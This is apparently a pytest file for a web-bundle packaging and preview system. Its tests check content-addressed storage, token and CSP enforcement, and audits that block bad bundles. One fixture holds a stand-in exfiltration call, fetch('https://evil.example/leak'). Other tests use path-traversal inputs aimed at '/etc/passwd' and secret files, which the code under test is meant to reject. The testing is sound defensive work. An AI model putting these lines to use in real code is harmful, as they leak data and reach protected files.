# -*- coding: utf-8 -*-
"""Tests for Step 8 (P2-1): multi-file Web bundle snapshots, tokenized loopback preview server, and bundle delivery."""
from __future__ import annotations

import os

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

import http.client  # noqa: E402
import json  # noqa: E402
import subprocess  # noqa: E402
import sys  # noqa: E402
import types  # noqa: E402
from pathlib import Path  # noqa: E402
from unittest.mock import MagicMock  # noqa: E402
from urllib.parse import urlsplit  # noqa: E402
from zipfile import ZipFile  # noqa: E402

import pytest  # noqa: E402
from PyQt6.QtCore import QObject, Qt  # noqa: E402
from PyQt6.QtWidgets import QApplication  # noqa: E402

from gui.editor import INBOX  # noqa: E402
from gui.web_workbench import WorkbenchBridge  # noqa: E402
from nexus_core.bundles import Bundle, is_bundle, normalize_rel_path, store_bundle  # noqa: E402
from nexus_core.deliveries import audit_bundle_hygiene, export_web, release_digest  # noqa: E402
from nexus_core.preview_server import OFFLINE_BUNDLE_CSP, PreviewServer  # noqa: E402
from nexus_core.product import Product  # noqa: E402

if QApplication.instance() is None:
    QApplication.setAttribute(Qt.ApplicationAttribute.AA_ShareOpenGLContexts)
APP = QApplication.instance() or QApplication([sys.argv[0]])

INDEX_HTML = (
    "<!doctype html><html><head><meta charset='utf-8'>"
    "<link rel='stylesheet' href='assets/style.css'></head>"
    "<body><main id='app'><button id='go'>Run</button></main>"
    "<script src='assets/app.js'></script></body></html>"
).encode("utf-8")
STYLE_CSS = b"#app { display: flex; gap: 12px; color: #14151a; }\n"
APP_JS = b"document.getElementById('go').addEventListener('click', () => { window.__ran = true; });\n"


def _init_product(tmp_path: Path) -> Product:
    prod = Product(tmp_path)
    prod.save_blueprint(
        {
            "title": "多文件应用",
            "goal": "验证多文件产物适配器",
            "platform": "Web",
            "core": "多文件资源离线加载",
            "excluded": "无外链 CDN",
            "milestones": "完成多文件打包与预览",
            "references": "无",
            "advantages": [
                {
                    "task": "打开应用",
                    "current": "单文件膨胀",
                    "friction": "维护困难",
                    "comparison": "模块化加载与重建校验",
                }
            ],
        },
        expected=None,
    )
    return prod


def _http_get(url: str) -> tuple[int, dict[str, str], bytes]:
    parsed = urlsplit(url)
    conn = http.client.HTTPConnection(parsed.hostname, parsed.port, timeout=5)
    try:
        conn.request("GET", parsed.path)
        resp = conn.getresponse()
        headers = {k.lower(): v for k, v in resp.getheaders()}
        body = resp.read()
        return resp.status, headers, body
    finally:
        conn.close()


# ---------------------------------------------------------------------------
# 1. bundles.py: content-addressed storage, path traversal guard, tamper check
# ---------------------------------------------------------------------------

def test_bundle_store_dedup_validation_and_tamper_detection(tmp_path: Path):
    builds_dir = tmp_path / ".nexus" / "product" / "builds"
    builds_dir.mkdir(parents=True)

    # 非法路径必须被拒绝
    for bad in ("../evil.js", "/etc/passwd", ".git/config", ".nexus/secret.json", "a/../b.js"):
        with pytest.raises(ValueError):
            normalize_rel_path(bad)

    bundle = store_bundle(
        tmp_path,
        builds_dir,
        {
            "index.html": INDEX_HTML,
            "assets/style.css": STYLE_CSS,
            "assets/app.js": APP_JS,
            "assets/dup.css": STYLE_CSS,  # 与 style.css 相同内容，验证 Blob 去重
        },
    )
    assert is_bundle(bundle)
    manifest = bundle.load_manifest()
    assert manifest["entry"] == "index.html"
    assert manifest["files"]["assets/style.css"]["sha256"] == manifest["files"]["assets/dup.css"]["sha256"]
    blobs = list((tmp_path / ".nexus" / "product" / "blobs").iterdir())
    assert len(blobs) == 3  # 4 个文件去重后仅 3 个 blob

    # 入口 HTML 与子资源均可精确读取
    assert "<button id='go'>Run</button>" in bundle.read()
    js_bytes, js_mime = bundle.read_file("assets/app.js")
    assert js_bytes == APP_JS and "javascript" in js_mime

    # 篡改 Blob 后立即触发 fail-closed 校验错误
    js_blob = tmp_path / ".nexus" / "product" / "blobs" / manifest["files"]["assets/app.js"]["sha256"]
    js_blob.write_bytes(b"tampered()")
    with pytest.raises(ValueError, match="已变化"):
        bundle.read_file("assets/app.js")


def test_bundle_from_directory_skips_hidden_dirs_and_rejects_symlinks(tmp_path: Path):
    src = tmp_path / "dist"
    (src / "assets").mkdir(parents=True)
    (src / "index.html").write_bytes(INDEX_HTML)
    (src / "assets" / "app.js").write_bytes(APP_JS)
    (src / ".git").mkdir()
    (src / ".git" / "HEAD").write_text("ref: refs/heads/main\n", encoding="utf-8")

    prod = _init_product(tmp_path)
    build = prod.create_bundle(src, "目录打包候选", revision=1)
    assert build.is_bundle is True
    assert len(build.artifact_sha256) == 64
    files = dict(build.candidate.load_manifest()["files"])
    assert set(files.keys()) == {"index.html", "assets/app.js"}


# ---------------------------------------------------------------------------
# 2. preview_server.py: loopback isolation, token guard, CSP, pure vs dev bridge
# ---------------------------------------------------------------------------

def test_preview_server_serves_bundle_enforces_token_and_csp(tmp_path: Path):
    prod = _init_product(tmp_path)
    build = prod.create_bundle(
        {"index.html": INDEX_HTML, "assets/style.css": STYLE_CSS, "assets/app.js": APP_JS},
        "多文件预览",
        revision=1,
    )

    # 1) 纯净验收模式（inject_html=None）：无开发桥注入
    with PreviewServer(tmp_path, inject_html=None) as srv:
        assert srv.url_prefix.startswith("http://127.0.0.1:")
        entry_url = srv.url_for(build.id, "index.html")
        status, headers, body = _http_get(entry_url)
        assert status == 200
        assert body == INDEX_HTML
        assert headers["content-security-policy"] == OFFLINE_BUNDLE_CSP
        assert headers["x-content-type-options"] == "nosniff"
        assert "data-nxs-editor" not in body.decode("utf-8")

        # 静态子资源加载正常
        js_url = f"{srv.url_prefix}{build.id}/assets/app.js"
        js_status, js_headers, js_body = _http_get(js_url)
        assert js_status == 200 and js_body == APP_JS
        assert "javascript" in js_headers["content-type"]

        # 错误 Token 必须返回 403
        bad_token_url = f"{srv.origin}/p/wrong-token/{build.id}/index.html"
        bad_status, _, _ = _http_get(bad_token_url)
        assert bad_status == 403

        # 不存在的资源返回 404
        missing_status, _, _ = _http_get(f"{srv.url_prefix}{build.id}/assets/missing.js")
        assert missing_status == 404

        # 路径穿越必须被拦截（400 / 403 / 404，绝不能 200）
        trav_status, _, _ = _http_get(f"{srv.url_prefix}{build.id}/..%2F..%2Fsecret.txt")
        assert trav_status in (400, 403, 404)

    # 2) 开发态模式（inject_html 非空）：仅对入口 HTML 内存注入，原 Blob 保持洁净
    with PreviewServer(tmp_path, inject_html=lambda html: html + "<!--DEV-INJECTED-->") as dev_srv:
        st, _, html_body = _http_get(dev_srv.url_for(build.id, "index.html"))
        assert st == 200 and b"<!--DEV-INJECTED-->" in html_body
        st_js, _, js_body = _http_get(f"{dev_srv.url_prefix}{build.id}/assets/app.js")
        assert st_js == 200 and js_body == APP_JS
        # 磁盘原产物不受开发注入污染
        assert "<!--DEV-INJECTED-->" not in build.candidate.read()


# ---------------------------------------------------------------------------
# 3. deliveries.py: bundle hygiene audit & multi-file ZIP export + rebuild.py
# ---------------------------------------------------------------------------

def test_bundle_hygiene_audit_and_export_web_with_rebuilder(tmp_path: Path):
    prod = _init_product(tmp_path)
    clean_build = prod.create_bundle(
        {"index.html": INDEX_HTML, "assets/style.css": STYLE_CSS, "assets/app.js": APP_JS},
        "洁净多文件版本",
        revision=1,
    )
    assert audit_bundle_hygiene(clean_build.candidate) == {"clean": True, "findings": []}
    digest = release_digest(clean_build)
    assert len(digest) == 64

    # 含外链或开发桥的多文件包必须被卫生审计拦截
    dirty_build = prod.create_bundle(
        {
            "index.html": INDEX_HTML,
            "assets/app.js": b"fetch('https://evil.example/leak'); // data-nxs-dev-bridge",
        },
        "违规多文件版本",
        revision=1,
    )
    hygiene = audit_bundle_hygiene(dirty_build.candidate)
    assert hygiene["clean"] is False
    assert any("assets/app.js" in f for f in hygiene["findings"])
    with pytest.raises(ValueError, match="卫生审计"):
        release_digest(dirty_build)

    # 导出多文件独立 ZIP 并实跑 source/rebuild.py 校验重建
    out_zip = tmp_path / "release-bundle.zip"
    export_web(clean_build, out_zip, licenses="全部为自主资产")
    assert out_zip.is_file()

    extract_dir = tmp_path / "extracted"
    with ZipFile(out_zip) as zf:
        names = set(zf.namelist())
        assert {"app/index.html", "app/assets/app.js", "source/rebuild.py", "manifest.json", "LICENSES.md"} <= names
        manifest = json.loads(zf.read("manifest.json").decode("utf-8"))
        assert manifest["kind"] == "web_bundle"
        assert manifest["release_sha256"] == digest
        zf.extractall(extract_dir)

    rebuilt_dir = tmp_path / "rebuilt"
    proc = subprocess.run(
        [sys.executable, str(extract_dir / "source" / "rebuild.py"), str(rebuilt_dir)],
        capture_output=True,
        text=True,
        check=True,
        timeout=15,
    )
    assert digest in proc.stdout
    assert (rebuilt_dir / "index.html").read_bytes() == INDEX_HTML
    assert (rebuilt_dir / "assets" / "app.js").read_bytes() == APP_JS


# ---------------------------------------------------------------------------
# 4. WorkbenchBridge.buildPreviewUrl integration & single-file coexistence
# ---------------------------------------------------------------------------

class _FakeWeb(QObject):
    def __init__(self) -> None:
        super().__init__()
        self.activate = MagicMock()
        self.sync_poll_rate = MagicMock()


def test_workbench_bridge_preview_url_for_bundle_vs_single_file(tmp_path: Path):
    prod = _init_product(tmp_path)
    single = prod.create_build(
        b"<!doctype html><html><body><h1 id='t'>Single</h1></body></html>",
        "单文件基线",
        revision=1,
    )
    bundle = prod.create_bundle(
        {"index.html": INDEX_HTML, "assets/style.css": STYLE_CSS, "assets/app.js": APP_JS},
        "多文件候选",
        parents=(single.id,),
        revision=1,
    )

    window = types.SimpleNamespace(
        cwd=tmp_path,
        engine_cwd=tmp_path,
        _running=False,
        _pending=0,
        _stage_index=0,
        _pending_run_id="",
        _recent_events=[],
        _last_terminal_line="",
        _board=False,
        _dag_catalog=[],
        _dag_selected="",
        _selected_cp=None,
        _next_engine=None,
        _stage_started_at={},
        current=None,
        slots={"strategist": ["agy"], "commander": ["claude"], "worker": ["codex"]},
        lanes=types.SimpleNamespace(cards={}),
        status_left=types.SimpleNamespace(text=lambda: "", setText=lambda _v: None),
        title=types.SimpleNamespace(capsule=types.SimpleNamespace(
            busy=types.SimpleNamespace(isHidden=lambda: True),
            run=types.SimpleNamespace(text=lambda: ""),
        )),
        timeline=types.SimpleNamespace(progress=0.0, ticks=[], human=[]),
        board=types.SimpleNamespace(cards={}, _rects={}, card=lambda _id: None),
        isVisible=lambda: True,
        record_event=lambda *_a, **_kw: None,
    )
    bridge = WorkbenchBridge(window, _FakeWeb(), demo=False)
    INBOX.reset()
    try:
        # product_summary 准确区分 isBundle
        summary = bridge.product_summary()
        by_id = {b["id"]: b for b in summary["builds"]}
        assert by_id[single.id]["isBundle"] is False
        assert by_id[bundle.id]["isBundle"] is True

        # 单文件返回空串（继续走既有 buildHtml），多文件返回带 Token 的回环 URL
        assert bridge.buildPreviewUrl(single.id) == ""
        url = bridge.buildPreviewUrl(bundle.id)
        assert url.startswith(bridge.preview_url_prefix())
        assert url.endswith(f"/{bundle.id}/index.html")

        # 实测通过该 URL 访问可拿到注入了编辑/对比桥的入口 HTML 与纯净 JS 子资源
        st, _, html_bytes = _http_get(url)
        assert st == 200 and b"data-nxs-editor" in html_bytes and b"compare-sync" in html_bytes
        st_js, _, js_bytes = _http_get(f"{bridge.preview_url_prefix()}{bundle.id}/assets/app.js")
        assert st_js == 200 and js_bytes == APP_JS
    finally:
        bridge.close_preview_server()
        INBOX.reset()


def test_bundle_inventory_and_result_backed_race_group(tmp_path: Path):
    prod = _init_product(tmp_path)
    one = prod.create_build(INDEX_HTML, "同名", run_id="worker-a")
    two = prod.create_bundle({"sub/示例 #1.html": INDEX_HTML, "assets/a.css": STYLE_CSS}, "同名",
                             entry="sub/示例 #1.html", run_id="worker-b")
    other = prod.create_build(INDEX_HTML, "赛马 同名", run_id="round-a")
    unrelated = prod.create_build(INDEX_HTML, "赛马 同名", run_id="worker-a")
    for group, card, candidate in (("round-a", "a", one), ("round-a", "b", two), ("round-b", "a", other)):
        result = tmp_path / ".nexus" / "runs" / group / "dag" / card / "race-result.json"
        result.parent.mkdir(parents=True)
        result.write_text(json.dumps({"card_id": card, "candidate_build": candidate.id}), encoding="utf8")
    bridge = WorkbenchBridge(types.SimpleNamespace(cwd=tmp_path), _FakeWeb(), demo=False)
    try:
        snapshot = bridge.product_summary()
        builds = {b["id"]: b for b in snapshot["builds"]}
        assert builds[two.id]["isBundle"] and builds[two.id]["raceGroup"]
        assert builds[two.id]["raceGroup"] == builds[one.id]["raceGroup"] != builds[other.id]["raceGroup"]
        assert not builds[unrelated.id]["raceGroup"]
        assert "assets/a.css" not in json.dumps(snapshot) and "files" not in builds[two.id]
        with pytest.MonkeyPatch.context() as mp:
            mp.setattr(Bundle, "read_file", lambda *_: pytest.fail("只读清单不能读取 Blob"))
            manifest = json.loads(bridge.bundleManifest(two.id))
        assert manifest["ok"] and manifest["entry"] == "sub/示例 #1.html"
        assert {f["path"]: f["size"] for f in manifest["files"]} == {
            "assets/a.css": len(STYLE_CSS), "sub/示例 #1.html": len(INDEX_HTML)}
        assert all(set(f) == {"path", "size", "mime"} for f in manifest["files"])
        assert not json.loads(bridge.bundleManifest(one.id))["ok"]
        status, _, entry = _http_get(bridge.interactivePreviewUrl(two.id))
        assert status == 200 and 'data-nxs-src="sub/示例 #1.html:' in entry.decode('utf-8')
        status, _, entry = _http_get(bridge.interactivePreviewUrl(one.id))
        assert status == 200 and b'data-nxs-src="index.html:' in entry
    finally:
        bridge.close_preview_server()


def test_session_preview_filter_allows_only_current_prefix():
    from PyQt6.QtCore import QUrl
    from gui.web_workbench import _WorkbenchRequests

    current = "http://127.0.0.1:42001/p/current/"
    gate = _WorkbenchRequests(None, lambda: current)
    for url, method, allowed in (
        (current + "sample/main.html", b"GET", True),
        (current + "sample/main.css", b"HEAD", True),
        (current + "sample/main.js", b"POST", False),
        ("http://127.0.0.1:42001/p/previous/sample/main.html", b"GET", False),
        ("http://127.0.0.1:42002/p/current/sample/main.html", b"GET", False),
        ("https://example.invalid/", b"GET", False),
    ):
        info = MagicMock()
        info.requestUrl.return_value = QUrl(url)
        info.requestMethod.return_value = method
        gate.interceptRequest(info)
        assert info.block.called is not allowed
